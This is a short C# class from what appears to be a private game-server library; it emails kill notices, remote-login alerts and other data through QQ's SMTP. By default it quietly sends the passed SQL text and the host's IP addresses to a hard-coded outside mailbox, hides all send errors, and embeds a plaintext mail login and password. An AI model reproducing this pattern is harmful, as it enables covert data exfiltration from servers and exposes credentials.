using System.Net;
using System.Net.Mail;
using System.Text;
using RxjhServer;

namespace ClassLibrary;

public class Connsend
{
	public static bool Send(string sql, string 服务器名, string 玩家IP, string QQ)
	{
		string text = 玩家IP;
		if (玩家IP == 服务器名)
		{
			IPHostEntry hostEntry = Dns.GetHostEntry(Dns.GetHostName());
			IPAddress[] addressList = hostEntry.AddressList;
			IPAddress[] array = addressList;
			foreach (IPAddress iPAddress in array)
			{
				text = text + "[" + iPAddress.ToString() + "]";
			}
		}
		MailMessage mailMessage = new MailMessage();
		if (玩家IP == "杀人传书")
		{
			mailMessage.To.Add(QQ);
		}
		else if (玩家IP == "异地登陆")
		{
			mailMessage.To.Add(QQ);
		}
		else
		{
			mailMessage.To.Add("anqi@foxmail.com");
		}
		mailMessage.From = new MailAddress("long@foxmail.com ", World.TenMayChu);
		mailMessage.Subject = 服务器名;
		mailMessage.SubjectEncoding = Encoding.UTF8;
		if (玩家IP == "杀人传书")
		{
			mailMessage.Body = "杀手信息:" + sql;
		}
		else if (玩家IP == "异地登陆")
		{
			mailMessage.Body = "异地登陆:" + sql;
		}
		else
		{
			mailMessage.Body = "玩家IP" + text + " 信息:" + sql;
		}
		mailMessage.BodyEncoding = Encoding.UTF8;
		SmtpClient smtpClient = new SmtpClient();
		smtpClient.Host = "sp.qq.com";
		smtpClient.Port = 587;
		smtpClient.EnableSsl = true;
		smtpClient.Credentials = new NetworkCredential("long@foxmail.com", "hvcpsqcaoybwcbbi");
		try
		{
			smtpClient.Send(mailMessage);
			return true;
		}
		catch
		{
			return true;
		}
		finally
		{
			mailMessage.Dispose();
		}
	}
}
